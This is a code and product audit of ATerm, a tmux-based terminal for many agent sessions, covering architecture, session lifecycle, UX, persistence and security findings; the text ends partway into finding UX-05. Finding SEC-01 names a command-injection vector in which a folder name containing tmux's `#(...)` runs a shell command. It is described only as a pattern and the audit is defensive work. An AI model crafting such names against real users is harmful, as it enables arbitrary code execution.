# ATerm code and product audit

**Date:** 2026-11-30 · **Author:** Claude (product lead developer review) · **Scope:** the `aterm/` package, `bin/`, `packaging/`, `tests/`, CI (`.github/workflows/tests.yml`), and the verification and spec documents (`docs/specification/ATerm_MVP_Specification.md`, `specs/001`–`006`, `.specify/memory/constitution.md` v2.2.0, `CHANGELOG.md`, `docs/backlog-plan.md`, `docs/audit-2026-11-30.md`), reviewed at `main` (`d9636ca`).

**Method.** Ten auditors each took one dimension: architecture, session lifecycle, agent-workflow UX, file viewer and editing, persistence, testing and CI, performance, UI polish and accessibility, security, and competitive strategy. A completeness critic then looked for gaps that cut across those dimensions. Every finding went through adversarial verification. Each high or critical finding was checked by three independent skeptics, and the skeptics corrected severity, evidence or scope wherever the claim went beyond what the code shows. Refuted findings were dropped and are listed in Appendix A. The work was read-only:

- No repository file, real `~/.config/aterm` or user tmux server was modified.
- The GUI was never launched.
- Probes ran in a scratch directory, on throwaway tmux sockets and under Xvfb.

All ten dimensions completed; none failed. About 120 verified findings were merged into the 82 distinct findings below. A duplicate keeps one ID and lists every dimension that raised it. Unless a finding says "Already tracked", it does not appear in `docs/audit-2026-11-30.md` or `docs/backlog-plan.md`.

---

## 1. Executive summary

**Verdict.** ATerm's core is unusually sound for a 0.1 tool. Agent sessions really do outlive the GUI, identity is saved before a session is created, session states are reported truthfully, and file writes are atomic and conservative. The weak part is everything above that core, which is what a developer running 5–15 agents touches all day:

- The embedded tmux runs on stock defaults: Esc arrives 500 ms late, Ctrl+B is swallowed, a status bar takes a row, and scrollback cannot be reached with the mouse.
- No terminal can signal that it needs attention.
- There are no keyboard shortcuts.
- Several bugs cost the user their place, their data or sight of a running agent.

Three findings are high severity and need fixing now:

- **SEC-01:** a project or folder name containing `#(...)` runs a shell command.
- **PERS-01:** loading a saved set silently discards unsaved edits.
- **UI-01:** pressing an arrow key in the project tree moves focus into a live agent.

All three are small, in-spec fixes.

**Top 5 strengths to preserve**
1. **The GUI and the sessions have separate lifetimes.** ATerm uses a dedicated `-L aterm -f /dev/null` server, session names derived from random IDs, exact `=name` targeting, identity saved on the GTK thread before the session exists, and no `kill-server` anywhere (`aterm/model.py:41-64`, `aterm/tmux.py:56-147`, `aterm/terminal.py:115-160`).
2. **Session state is reported truthfully.** Detached, unknown and ended are separate states. A query error is never shown as "ended", `pane_dead` is honoured, and nothing is "recovered" by relaunching (`aterm/tmux.py:40-53`, `aterm/app.py:486-558`, `1485-1517`).
3. **Persistence and saves are conservative.** One atomic-write primitive fsyncs the file and its directory (`aterm/atomicfile.py:32-64`). Config is validated strictly and never overwritten when invalid (`aterm/config.py:209-237`). There are two levels of conflict detection, strict UTF-8 and NUL refusal, and Save writes through symlinks (`aterm/viewer.py:42-52`, `343-363`, `481-494`).
4. **Subprocesses are disciplined.** No call uses `shell=True`, every call is a typed argv, every subprocess runs off the GTK thread with a 5 s bound, and nothing polls (`aterm/tmux.py:352-378`, `aterm/app.py:1659-1663`).
5. **The tests and the grid design are good.** 397 tests pass in about 25 s. Regressions get a failing test first, and CI fails if any test is skipped (`.github/workflows/tests.yml:27-40`). The grid moves the live VTE widgets instead of attaching second tmux clients (`aterm/workspace.py:70-89`).

**Top 5 risks**
1. **SEC-01:** a folder name can run code, or silently start the shell (and an agent with broad permissions) in `$HOME` instead of the project.
2. **PERS-01:** loading a set destroys unsaved edits in every project, behind a dialog that says files "are not touched".
3. **UI-01, SESS-01, SESS-02:** input reaches the wrong place or arrives degraded on the main path. Arrow keys in the navigator end up in an agent, Esc is 500 ms late, Ctrl+B is swallowed, and the mouse wheel sends Up/Down to the agent (inferred, not observed in the app).
4. **Running agents can become invisible.** Causes include a set load (PERS-02), an ambiguous creation failure (SESS-05), a reconciliation race (SESS-04), a TMUX_TMPDIR mismatch (CRIT-07) and an exception during discovery (CRIT-03). No UI lists sessions that are on the aterm server but not in the config.
5. **The lifetime guarantees are not checked by automated tests against a real tmux** (QA-01), the smoke test cannot tell a healthy start from a stall (QA-03), and the acceptance evidence predates the code that changed (QA-02).

**Product thesis:** *ATerm should be the most reliable desktop home for many long-running agents across many projects: tmux made invisible, and "which agent needs me now?" answered at a glance, without becoming an IDE or an orchestrator.*

---

## 2. Scorecard

| Dimension | Score/10 | Rationale |
|---|---|---|
| Architecture & module boundaries | 5 | Clean pure modules with no import cycles. An 86-method controller and state rebound on rollback produce real defects (ARCH-01/02). |
| Terminal & tmux session lifecycle | 6 | The lifetime invariants hold in code. Stock tmux defaults and several paths that orphan sessions weaken the experience. |
| Agent-workflow UX (multi-project, many agents) | 3 | Strong foundation, but nothing signals attention, there are no shortcuts, and both the grid and the navigator lose the user's place. |
| File browsing, viewer & editing | 5 | Careful save path. Undo is missing, special files are not guarded against, and performance falls off sharply with file size. |
| Persistence, config, saved sets & window state | 6 | Atomic and strict. The weak spot is where saved sets meet the UI (PERS-01/02), plus no schema version. |
| Testing, CI & verification | 6 | 397 passing tests and good discipline. No test runs a real tmux, the smoke test is weak, and the evidence is stale. |
| Performance, responsiveness & resource use | 5 | Sound process model. Several costs grow badly with size on the GTK thread: keystrokes, tree fill, grid reflow. |
| UI polish, keyboard-first, accessibility & HIG | 4 | Native, theme-neutral chrome. Keyboard-first use is immature and focus can be stolen into agents. |
| Security & safety | 6 | Good argv and identity hygiene. Format expansion in `-c` (SEC-01) is a real hole. |
| Competitive benchmark & product strategy | 5 | Persistence and truthfulness lead the field. The agent-facing layer above them is thin. |
| Completeness critic | n/a | Not scored. Contributed 15 findings across startup, isolation, OS integration and viewer edge cases. |

---

## 3. Priority list

| # | ID | Severity | Effort | Scope | Why it matters |
|---|---|---|---|---|---|
| 1 | SEC-01 | high | S | in-spec | A folder name in a cloned repo can run a shell command. Ordinary names such as `C#Sharp` silently start agents in `$HOME`. |
| 2 | PERS-01 | high | S | in-spec | Silent loss of unsaved edits across every project, after a dialog that says nothing is touched. |
| 3 | UI-01 | high | S | in-spec (contract edit) | Arrow-key browsing in the navigator moves focus into a live agent; Down then Enter can answer its permission prompt. |
| 4 | SESS-01 | medium | S | in-spec (prefix: owner) | Esc arrives 500 ms late and Ctrl+B is swallowed in every agent terminal. A status row leaks internal IDs. |
| 5 | SESS-02 | high | M | in-spec (remedy choice: owner) | Reading back agent output is the most frequent action. History is hidden, capped at 2,000 lines, and the wheel likely sends arrow keys. |
| 6 | CRIT-04 | medium | S | in-spec | Every ended tab shows a dead "Reattach" button on every startup, which implies a recovery that does not exist. |
| 7 | UX-01 | medium | S | in-spec | Opening a file while the grid is shown blanks every terminal tab, so live agents look dead. |
| 8 | EDIT-02 + SESS-03 | medium | S | in-spec | A FIFO, device symlink or stalled mount can block both workers and freeze create/close/reconnect, or exhaust memory. |
| 9 | PERS-02 | medium | S | in-spec (adopt UI: owner) | A set load leaves running agents with no tab and no warning. |
| 10 | ARCH-01 | medium | M | in-spec | After one failed config write, renames and closes are silently not saved until restart. |
| 11 | ARCH-02 | medium | S–M | in-spec | Every rename or move collapses the navigator, resets the file tree and exits the grid. |
| 12 | CRIT-03 | medium | S | in-spec | A tmux timeout during startup discovery leaves every project with no tabs and no Retry. |
| 13 | EDIT-01 | medium | M | in-spec | Spec 003 FR-1 requires undo/redo; it does not exist, and a code comment says it does. |
| 14 | EDIT-04 | medium | M | in-spec | Save silently overwrites read-only files and splits hard links. |
| 15 | QA-01 + QA-03 + QA-02 | medium | M | in-spec | The lifetime promise has no automated check against a real tmux, and the evidence for it is not pinned to the code it covers. |

---

## 4. Detailed findings

### 4.1 Architecture & module boundaries

#### ARCH-01 — After a failed config write, open tabs refer to detached objects, so later renames and closes are silently not saved
- **Severity:** medium · **Kind:** bug · **Effort:** M · **Scope:** in-spec · **Dimensions:** Architecture; Persistence
- **Evidence:** `aterm/app.py:684-704`, `594-598`, `632-639`, `662-671`, `1409-1418`, `1641-1649`; `aterm/workspace.py:136-155`; `tests/unit/test_group_actions.py:160-174`; `docs/backlog-plan.md:43-45`
- **Description:** `_mutate_and_save`/`_commit` roll back with `self.state = before`, where `before` is a deep copy. That replaces every Group, Project and Terminal object. Tab closures and `TerminalTab` callbacks still hold the original objects. After one failed save (disk full, read-only filesystem, a permission error), `rename_terminal` returns True and relabels the tab, but `config.json` keeps the old name. Closing a terminal kills its session but leaves its entry in the config, so it comes back as "Session ended" at the next launch. The backlog deferred LIF-4 because a rollback "already exists"; this defect is in that rollback.
- **Recommendation:** Look up `(project_id, terminal_id)` when each callback runs, as viewers already do (`aterm/app.py:916-927`). Alternatively, roll back in place, restoring list membership as well as fields. Add a regression test: failed commit, then rename and close through the captured references, then assert both reach disk.
- **Verification:** Confirmed with a scratch pytest probe. A second pass reproduced it and rated it low: the trigger is rare, the damage is metadata only, and the original failure does show an error. Name input is validated in advance (`aterm/dialogs.py:324-326`), so the realistic trigger is a `ConfigError`.

#### ARCH-02 — Every metadata commit rebuilds the navigator and re-sends the selection: groups collapse, the file tree is re-rooted, the grid exits
- **Severity:** medium · **Kind:** bug/ux-gap · **Effort:** S–M · **Scope:** in-spec · **Dimensions:** Architecture; Agent-workflow UX
- **Evidence:** `aterm/app.py:696-715`, `261-279`, `596-599`, `1400`; `aterm/navigator.py:89-118`, `146-167`, `177-178`, `193-197`; `aterm/files.py:102-109`; `tests/unit/test_navigator.py:97-106`; `CHANGELOG.md:98-100`
- **Description:** `_commit` calls `navigator.load()`. That clears the store and expands only the selected project's group. `select_project` then always fires `_on_project_selected`, which calls `exit_grid()` and `file_tree.set_root()`. Renaming a terminal, the most common way to tell agents apart, resets the navigator layout, the file-tree position and any grid view. The selection is held in three places (model, navigator, workspace) and kept in sync by re-sending it.
- **Recommendation:** Save the expanded group IDs before `store.clear()` and restore them afterwards. Skip the callback in `select_project`/`load` when the ID has not changed, or pass a reason such as `refresh=True`. Do not make `on_project_selected` a no-op: re-activating a row is a documented refresh (`navigator.py:193-197`, `CHANGELOG.md:98-100`). Update `test_selected_project_survives_reload`, which locks in the extra callback. Longer term, give the selection one owner (see ARCH-03).
- **Verification:** Confirmed by scratch probes. Corrections: `app.py:1400` is a single direct load, not a second load; and on a commit the grid is exited, not left visible.

#### ARCH-03 — `AtermApplication` is a god controller; each extension adds pure logic plus more controller methods
- **Severity:** low · **Kind:** tech-debt · **Effort:** L · **Scope:** in-spec · **Dimensions:** Architecture
- **Evidence:** `aterm/app.py:107-1663` (86 methods; 1312 → 1848 lines between 1b89c58 and 9f9ed76; changed in 11 of 27 commits), `290-423`, `916-1289`, `998-1118`, `1547-1564`, `1773-1832`, `187`, `216`; spec §2
- **Description:** One class owns the lifecycle, geometry, saved sets, reconciliation, CRUD with rollback, menus, viewer save flows, bulk quit, terminal create/close and process queries. Tests reach 20 private names, and 14 test files must build the full GTK app.
- **Recommendation:** Split it test-first and without behaviour change. First a display-free session service; then a `StateStore` with id-keyed change notification, which fixes ARCH-01/02 and enables UX-02; then viewer and sets controllers. `app.py` keeps only wiring.
- **Already tracked:** `docs/audit-2026-11-30.md:76-81` (critic notes); `docs/backlog-plan.md:43-45` (LIF-1/3/4 deferred "until a change forces a touch").
- **Verification:** Lowered from medium to low. Spec §2 asks only for "reasonably separate" logic, and the tmux command building already lives in `tmux.py`. CI runs the display-gated tests under Xvfb, so this costs testability, not coverage.

#### ARCH-04 — The config and set schema is closed and unversioned, so any additive field breaks a downgrade
- **Severity:** low · **Kind:** risk · **Effort:** S–M · **Scope:** in-spec · **Dimensions:** Architecture; Persistence
- **Evidence:** `aterm/config.py:33-36`, `78-96`; `aterm/app.py:142-151`; `aterm/sets.py:64-85`, `121-135`; `tests/unit/test_config.py:171`; spec §8 (line 301)
- **Description:** Unknown keys are rejected at every level (a probe with `{"version": 2, "groups": []}` raises), and there is no version or migration step. The first release that adds a field will make older builds (`stable`/`v0.1.0`) show "Cannot read configuration" and quit.
- **Recommendation:** Add an optional `version` now (missing means 1), a `migrate()` chain before validation, and a specific message: "written by a newer ATerm (schema N)". Keep the allow-list strict within a known version.
- **Verification:** The risk is latent: the allow-sets are identical in v0.1.0 and main. No data is lost, and the error already names the rejected field. Unknown top-level set keys are tolerated. Showing unsupported sets as disabled menu items would change spec 002 FR-7 and needs owner sign-off.

#### ARCH-05 — Dead and duplicate code, and the atomic-write consolidation (P2-2) is incomplete
- **Severity:** low · **Kind:** tech-debt · **Effort:** S · **Scope:** in-spec · **Dimensions:** Architecture; Persistence; Performance
- **Evidence:** `aterm/app.py:132-133`, `382-422` (an unreachable `_rebuild_sets_menu`), `1720-1755`, `63`, `977`; `aterm/terminal.py:3-6`, `163-190`; `aterm/config.py:12`, `16`, `240-250`; `aterm/sets.py:17`, `86-96`; `aterm/viewer.py:12`; `aterm/windowstate.py:93-121` (its own writer, no directory fsync), `:96` (mkdir without mode 0700); `aterm/atomicfile.py:1-7`
- **Description:** About 120 dead lines: the unreachable set-menu path, unused `_fsync_directory` copies, and unused `tempfile` imports. `window.json` bypasses `write_atomic`. On a fresh install its 400 ms debounce usually fires before any config write, so `~/.config/aterm` is created with umask permissions (usually 0755) and never tightened. The files inside are 0600.
- **Recommendation:** Delete the dead paths. Route `save_geometry` through `write_atomic`. Create or tighten the config directory to 0700 at startup. Add a linter (QA-08). The stale creation-failure docstring is covered by SESS-05.
- **Already tracked:** partly. `docs/audit-2026-11-30.md:86-87` and `docs/backlog-plan.md:68-69` mark P2-2 done; `retitle_viewer` (`aterm/workspace.py:257-269`) was already decided "no action" (`docs/backlog-plan.md:46`).
- **Verification:** The claim of an unused `Group` import was refuted; it is used at `config.py:101` and `169`.

### 4.2 Terminal & tmux session lifecycle

#### SESS-01 — The dedicated tmux server runs on stock defaults: Esc delayed 500 ms, Ctrl+B taken by the prefix, a status bar, no focus events or titles
- **Severity:** medium · **Kind:** ux-gap · **Effort:** S · **Scope:** in-spec for `escape-time`, `status off` and `focus-events`; **needs-owner-approval** for any prefix change · **Dimensions:** Session lifecycle; Agent-workflow UX; UI polish; Competitive
- **Evidence:** `aterm/tmux.py:66-81`, `116-127`, `223-247`, `313-324`; installed tmux 3.4 man page; isolated-socket probes; `specs/001-aterm-mvp/plan.md:178`, `research.md:160-171`, `research.md:646`; `quickstart.md:157` (S1); `tests/acceptance/results.md:114`; spec §5.2 (line 168), §5.3
- **Description:** `-f /dev/null` correctly keeps the user's `~/.tmux.conf` out. The only options ATerm sets are the three survival options, so every terminal inherits stock tmux 3.4 behaviour:
  - Esc reaches the program 500 ms late. Esc is how users interrupt Claude Code, and vim uses it constantly.
  - Ctrl+B is the tmux prefix. It reaches the program only when pressed twice, and `C-b c`/`C-b %` can create windows ATerm does not model.
  - A status line takes a row in every terminal and every grid cell. It shows a truncated `[aterm_…` internal name.
  - `focus-events` and `set-titles` are off.
  Probes confirmed: `escape-time 500`, prefix `C-b`, `status on`, `status-left "[#{session_name}] "` (length 10), `focus-events off`, `set-titles off`, `history-limit 2000`.
- **Recommendation:** Set ATerm-owned options on the dedicated server only. Apply them before the first attach and again in `ensure_safe_server`: `escape-time 10` (or 0), `status off`, `focus-events on`. Treat the prefix as an owner decision. Removing it also removes `Ctrl-b d` detach, which is approved decision 2 and acceptance row S1, and removes copy-mode, the only route to history today (see SESS-02). Assert the argv in `tests/unit/test_tmux.py`, read the values back in a real-tmux test (QA-01), and re-run B5 and D1–D7.
- **Already tracked:** partly. `specs/001-aterm-mvp/research.md:160-171` (D2) records "status on" and the loss of user keybindings as an open product decision. The escape-time latency and the Ctrl+B conflict with agents are not tracked.
- **Verification:** Six passes across four dimensions. Two UI-dimension skeptics kept it high, because it affects every terminal on the main path; the others settled on medium, since there is no data or session loss and workarounds exist. `C-b d` only detaches, and ATerm shows its Reattach page.

#### SESS-02 — Scrollback is unreachable in practice: the 5,000-line VTE limit has no effect, tmux keeps 2,000 lines behind Ctrl+B [, and the wheel likely sends arrow keys
- **Severity:** high · **Kind:** ux-gap/risk · **Effort:** M · **Scope:** in-spec for an explicit `history-limit` and the documentation fix; the choice of remedy needs an owner decision; a find bar is **needs-owner-approval** · **Dimensions:** Session lifecycle; Agent-workflow UX; Performance; Competitive
- **Evidence:** `aterm/terminal.py:24-26`, `209`, `341`; `aterm/tmux.py:66-81`, `116-127`, `223-247`; `tests/unit/test_terminal_states.py:131-136`; `docs/verification-report.md:83`; `specs/001-aterm-mvp/tasks.md:173` (T046); `specs/001-aterm-mvp/contracts/terminal-interaction.md:19` (stale "512 lines"); spec §5.3 (line 178), line 206
- **Description:** The VTE child is a tmux client, which draws on the alternate screen. VTE keeps no scrollback there, so the 5,000-line bound never applies. The real history is tmux's default of 2,000 lines, reachable only through copy-mode (Ctrl+B [), which no ATerm document mentions. With tmux mouse off, VTE's alternate-scroll mode turns wheel events into Up/Down keys, so scrolling over Claude Code or Codex walks prompt history instead of output. Nothing in `aterm/` calls `search_set_regex`. The verification report presents the VTE bound as compliance evidence.
- **Recommendation:**
  - Set `history-limit` explicitly, in the same invocation and before `new-session`; it only affects panes created afterwards.
  - Decide with the owner who owns history:
    - (a) `terminal-overrides 'xterm*:smcup@:rmcup@'`: VTE scrollback, wheel and selection work natively and the clipboard contract is kept, but redraws pollute the history.
    - (b) tmux `mouse on`: changes drag selection (spec §6 line 218) and re-opens D2/D4/D6.
    - (c) A throttled, off-thread `scroll-event` handler that enters `copy-mode -e -t =<name>`.
  - Correct `verification-report.md:83` and the contract text.
  - Document Ctrl+B [ as the interim workaround.
- **Verification:** Not a spec violation: spec line 206 accepts that tmux keeps its own history. The fault is usability plus misleading evidence. The wheel-to-arrow behaviour is inferred from VTE defaults and was not observed in the running app. Two dimensions kept high; Performance and Competitive rated medium. Raise to definitively high once the wheel-to-arrow behaviour is confirmed against a real permission menu.

#### SESS-03 — One 2-thread pool serves tmux commands, directory scans and unbounded file reads
- **Severity:** medium · **Kind:** risk · **Effort:** S · **Scope:** in-spec · **Dimensions:** Architecture; Session lifecycle; Performance
- **Evidence:** `aterm/app.py:117-119`, `124-126`, `874-879`, `1008-1017`, `1034-1043`, `1328-1331`, `1547-1564`, `1659-1663`; `aterm/files.py:47-50`; `aterm/viewer.py:55-58`; `aterm/tmux.py:345`, `393-413`
- **Description:** `AsyncRunner(max_workers=2)` runs discovery, safety, create, kill, state checks, process queries, tree scans and viewer reads. Only tmux calls have a timeout. Two stuck reads (two different FIFOs, or a stalled NFS/FUSE/sshfs mount) block every session operation: "+" stays disabled and Quit-and-close refuses. Bulk quit runs `list-panes` plus a full `ps -eo` per terminal, one after another.
- **Recommendation:** Give tmux control work its own executor. Take one `ps` snapshot per bulk-quit dialog. Bound reads as in EDIT-02. Add a test where a blocked read must not delay a tmux future.
- **Verification:** Starving the pool needs two distinct files, because `_pending_viewers` deduplicates (`app.py:871-879`). A FIFO unblocks when a writer appears. A stuck worker probably also hangs process exit (inferred). `os.path.isdir` on the GTK thread (`app.py:1313`) can block directly on a stalled mount. The `ps` cost is likely under a second. The Architecture pass rated it low.

#### SESS-04 — A terminal created during reconciliation is shown as "ended"; closing it orphans a live session
- **Severity:** low · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** Session lifecycle
- **Evidence:** `aterm/app.py:300-301`, `486-509`, `537-558`, `1306-1368`, `1406-1408`, `1532-1537`, `1599-1600`; `aterm/terminal.py:315-320`
- **Description:** `register_terminal` adds the terminal before the worker runs. If `_reconcile` runs on an older snapshot, the tab shows as ended without Reattach. `_attach_terminal` then returns early because a tab exists. Closing that "ended" tab deletes the entry with no kill and no fresh check.
- **Recommendation:** Skip terminals whose creation is in flight, or let `_attach_terminal` replace an ended or unknown tab. Run `has-session` before the ended-close path deletes anything. Add a test that interleaves a creation with reconciliation.
- **Verification:** Lowered from medium. The state corrects itself at the next startup, the window is narrow, and the orphan is an idle shell, not an agent.

#### SESS-05 — An ambiguous creation failure deletes the saved identity; dead code and a passing test document the opposite rule
- **Severity:** low · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** Session lifecycle; Testing; Architecture
- **Evidence:** `aterm/app.py:63`, `1380-1399`; `aterm/tmux.py:358-363`; `aterm/terminal.py:3-6`, `150-160`, `163-190`; `tests/unit/test_create_flow.py:64-80`; `tests/unit/test_creation_thread.py:92-115`; spec §8 (line 303)
- **Description:** On any exception, including a `TmuxError` from a timeout when the session may in fact exist, `_finish_terminal_creation` removes the entry. Reconciliation only walks configured terminals, so a live session becomes unmanageable. `create_terminal` is unused since 9f9ed76, yet its docstring and `test_create_flow` still assert "keep the association". The suite therefore defends two opposite contracts.
- **Recommendation:** Delete the entry only on a definite non-zero `new-session`. On a timeout, try an exact `kill-session -t =name` first, or keep the entry and show it as "unknown". Delete `create_terminal` and move its tests. Fix the docstrings. Add a test where `TmuxError` is raised during `new-session`.
- **Verification:** Lowered to low. An orphan needs a 5 s stall on a local server, and what leaks is a fresh idle shell.

#### SESS-06 — Bulk close stops at the first tmux timeout, and its process list does not say which session runs what
- **Severity:** low · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** Session lifecycle
- **Evidence:** `aterm/app.py:1034-1043`, `1052-1055`, `1071-1105`; `aterm/tmux.py:362-365`; `aterm/dialogs.py:252-256`
- **Description:** A `TmuxError` inside the loop stops the remaining kills, and the sessions already closed are not pruned. The confirmation flattens processes ("bash, claude, node") and shows raw `aterm_t_…` names, even though the data is grouped per session until `app.py:1052-1055`.
- **Recommendation:** Catch the error per session. Group processes under the terminal and project name.
- **Verification:** Sessions that were killed probably show as ended immediately in the running GUI, not only on the next launch.

#### SESS-07 — 24-bit colour is downsampled to 256 colours
- **Severity:** low · **Kind:** ux-gap · **Effort:** S · **Scope:** in-spec · **Dimensions:** Session lifecycle
- **Evidence:** `aterm/tmux.py:66-81`, `223-247`; `aterm/terminal.py:210`; `specs/001-aterm-mvp/research.md` D3 (84-87), D6 (207-214)
- **Description:** No `terminal-features` RGB is declared. On an isolated tmux 3.4 socket, `\e[38;2;255;100;7m` arrived at the client as `\e[38;5;202m`, and `client_termfeatures` lacked RGB.
- **Recommendation:** Append `terminal-features 'xterm-256color:RGB'` before clients attach; existing clients need to reattach. Setting `COLORTERM` globally departs from D6, so update D6 alongside it.
- **Verification:** The probe client ran in a `script` pty, not a VTE. The built-in feature tables suggest the same result under VTE. Confirm with `tmux -L aterm display -p '#{client_termfeatures}'`.

#### SESS-08 — Proposal: user-triggered recovery for ended terminals ("Remove N ended terminals", "Start new shell here")
- **Severity:** low · **Kind:** feature-proposal · **Effort:** M · **Scope:** needs-owner-approval · **Dimensions:** Session lifecycle; Competitive
- **Evidence:** `aterm/terminal.py:315-320`; `aterm/app.py:537-558`, `1532-1545`, `1582-1600`; spec lines 34, 208, 210; constitution principle II (line 119)
- **Description:** After a reboot every tab shows as ended, and each one needs its own modal dialog to close. Spec §5.6 forbids only automatic replacement presented as recovery.
- **Recommendation:** The stronger half is a single-confirmation "Remove N ended terminals" that does not quit. "Start new shell here" would mint a new identity, keep the name and position, and never launch an agent.
- **Verification:** Recreating a terminal is already one click with no directory picker, and `next_terminal_name` reuses free default names. "Quit and Close All Sessions…" already clears ended entries, but it also quits. The terminal model stores no working directory, so "here" can only mean the project root.

#### SESS-09 — Proposal: let Ctrl+V reach the program when the clipboard holds only an image
- **Severity:** medium · **Kind:** feature-proposal · **Effort:** S–M · **Scope:** needs-owner-approval (constitution V amendment) · **Dimensions:** Session lifecycle; UI polish
- **Evidence:** `aterm/terminal.py:33-54`, `75-76`, `88-92`, `98-108`; spec §6 lines 221, 226; `.specify/memory/constitution.md:227-228`; `specs/001-aterm-mvp/contracts/terminal-interaction.md` item 4 ("MUST NOT … feed `0x16`")
- **Description:** Ctrl+V is always consumed and handed to `paste_clipboard`, which pastes text only. With only a screenshot on the clipboard, nothing reaches the agent, so the usual way to hand an image to Claude Code or Codex does not work.
- **Recommendation:** If approved: call `Gtk.Clipboard.request_targets` asynchronously (never `wait_*`). Keep the native text paste when text is present; otherwise `feed_child(b"\x16")`. Add a real-keyboard D row. In the meantime, document and verify Ctrl+Shift+V as a likely workaround.
- **Verification:** The current code implements the ratified contract faithfully. Ctrl+Shift+V is passed through to VTE and probably sends `0x16`, but that was not verified at runtime. The agents' image-paste behaviour is external and unverified. The Session-lifecycle pass rated it low.

### 4.3 Agent-workflow UX

#### UX-01 — Opening a file while the group grid is shown blanks every terminal tab and hides the way back
- **Severity:** medium · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** Agent-workflow UX
- **Evidence:** `aterm/workspace.py:96-110`, `164-167`, `168-200`, `202-210`, `282-294`; `aterm/app.py:254-263`, `857-911`; `aterm/navigator.py:177-178`, `194-198`; `specs/005-terminal-grid/spec.md:21-22` (FR-7)
- **Description:** The FILES pane stays usable during the grid. Opening a new or already-open file calls `show_project`, which switches the stack without leaving the grid. The terminal widgets stay in the grid cells, so the project's terminal tabs are empty pages, and "Back to tabs" has scrolled away with the grid header. It was reproduced against `Workspace` by three skeptics: the visible child was `p1`, `grid_active()` returned True, and the terminal page had 0 children. Blank terminals look like dead agents.
- **Recommendation:** Exit the grid first in any non-grid reveal, with a guard against recursion through `exit_grid → show_project`. Add a regression test in the style of `tests/unit/test_grid_app.py`.
- **Verification:** Lowered from high to medium. The state is transient, no session is affected, and there are three ways out. Refuted: the claim that this is the root cause of the deferred E9 "grid blank-terminal" report. E9's symptom differs and E9 is recorded as PASS (`tests/acceptance/results.md:99`). Do not add a backlog note saying it explains E9.

#### UX-02 — No attention signal: nothing shows which terminal rang the bell, ended or produced output while unseen
- **Severity:** medium · **Kind:** feature-proposal · **Effort:** M · **Scope:** needs-owner-approval · **Dimensions:** Architecture; Session lifecycle; Agent-workflow UX; UI polish; Competitive
- **Evidence:** `aterm/terminal.py:244`, `280-320`, `340-349` (only `child-exited`, `key-press-event`, `selection-changed` are connected); `aterm/navigator.py:58`, `99-106`; `aterm/workspace.py:144-162`, `355-361`; `aterm/app.py:93`, `1405-1430`, `1534`, `1775`; `aterm/tmux.py:228-246`; spec §1.2 (line 32), §4 (line 126); `.specify/memory/constitution.md:63-70`
- **Description:** With many agents, the main question is which one needs the user. Every terminal stays attached, including hidden ones, and tmux defaults forward BEL to the client, so VTE would emit `bell`. Nothing listens: no badge, no urgency hint, no notification, and the window title is constant. Terminal state is a private string with no change signal, so the navigator could not show it anyway.
- **Recommendation:** Propose an agent-neutral spec 007, built only on signals the terminal emits:
  - Tier 1: mirror known states onto tabs and rows (see UX-04).
  - Tier 2: on VTE `bell` in a hidden tab, put a badge on the tab, project and group; set the urgency hint when the window is unfocused; clear on view.
  - Tier 3 (optional): an unseen-output dot.
  Build the id-keyed state store (ARCH-03) first. Keep "silence after activity" as a separate question. Never parse agent output.
- **Verification:** Lowered from high to medium: this is a missing capability, not a defect. The constitution treats §1.2 exclusions as "refused categories", so approval means an explicit amendment or spec. A `contents-changed` activity flag would fire constantly while the tmux status clock redraws, unless `status off` is set (SESS-01). Bell forwarding, Claude Code's `terminal_bell` setting and the competitor features are unverified. VTE's audible bell may still beep, but it says nothing about which terminal rang. The grid already shows one group's terminals at once.

#### UX-03 — No keyboard shortcuts and no quick switcher
- **Severity:** medium · **Kind:** ux-gap · **Effort:** M · **Scope:** needs-owner-approval · **Dimensions:** Agent-workflow UX; UI polish; Competitive
- **Evidence:** no `set_accels_for_action`, `AccelGroup` or `Gio.SimpleAction` anywhere in `aterm/`; `aterm/terminal.py:33-54`, `412-415`; `aterm/viewer.py:193`, `304-321`; `aterm/app.py:735-742`, `1693-1771`, `1764-1768`, `1773-1836`; `specs/001-aterm-mvp/tasks.md:108` (T029); constitution lines 227-238
- **Description:** New terminal, close, next/previous tab, jump to project or terminal, rename and the grid have no keys, and there is no "Group › Project › Terminal" switcher. A focused VTE consumes most chords, and GtkNotebook's Ctrl+PgUp/PgDn very likely never reaches the notebook (inferred).
- **Recommendation:** Propose a keymap built on Gio actions using Ctrl+Shift or Alt chords (for example Ctrl+Shift+T, Ctrl+Shift+W, F6 to cycle panes, Ctrl+Shift+P for a switcher over names already in the config), plus a `GtkShortcutsWindow`. Window accelerators fire before VTE, so avoid chords that agents read. One pass flagged Ctrl+PgUp/PgDn as the riskiest choice. Re-run D7.
- **Verification:** "Everything needs the mouse" is overstated. Arrow keys, Enter and type-ahead work once the navigator has focus (but see UI-01), and F10 opens the menu bar. The real gap is leaving a VTE and the actions listed above. The MVP deliberately added no window accelerators (T029), so this needs owner approval.

#### UX-04 — Tab labels, navigator rows and the window title do not show session state ATerm already knows
- **Severity:** low · **Kind:** ux-gap · **Effort:** S · **Scope:** in-spec (presentation of existing state; owner sign-off advisable) · **Dimensions:** Session lifecycle; Agent-workflow UX; UI polish; Competitive
- **Evidence:** `aterm/terminal.py:282-320`; `aterm/workspace.py:257-280` (the viewer dirty mark is a precedent), `337-342`, `384-441`; `aterm/navigator.py:97-106`; `aterm/app.py:93`, `98-105`, `537-551`, `1485-1516`, `1775`; spec line 208
- **Description:** Ended, detached and unknown are shown only inside the tab's page. The label stays "Terminal 3", the navigator rows carry only names, and the title is always "ATerm".
- **Recommendation:** Dim the label or add a suffix for ended, a marker for detached or unknown, and a tooltip with the session name and state. Show a "known ended" count on project rows. Set the title to `<project> — ATerm`. Drive this from a stored state flag or CSS class, not from parsing label text (`docs/audit-2026-11-30.md:84-85`). Program-set OSC titles would need `set-titles` plus a handler, and that part needs approval.
- **Verification:** The grid already shows status pages for one group at a time. Detached and unknown mostly occur at startup. The Competitive pass treated the navigator indicators as needing approval.

#### UX-05 — Restart restores the sessions but not the working context
- **Severity:** low · **Kind:** ux-gap · **Effort:** S · **Scope:** needs-owner-approval · **Dimensions:** Agent-workflow UX
- **Evidence:** `aterm/model.py:136-141`; `aterm/navigator.py:90-117`; `aterm/app.py:320-325`, `486-509`, `1419-1430`; `aterm/workspace.py:57-61`
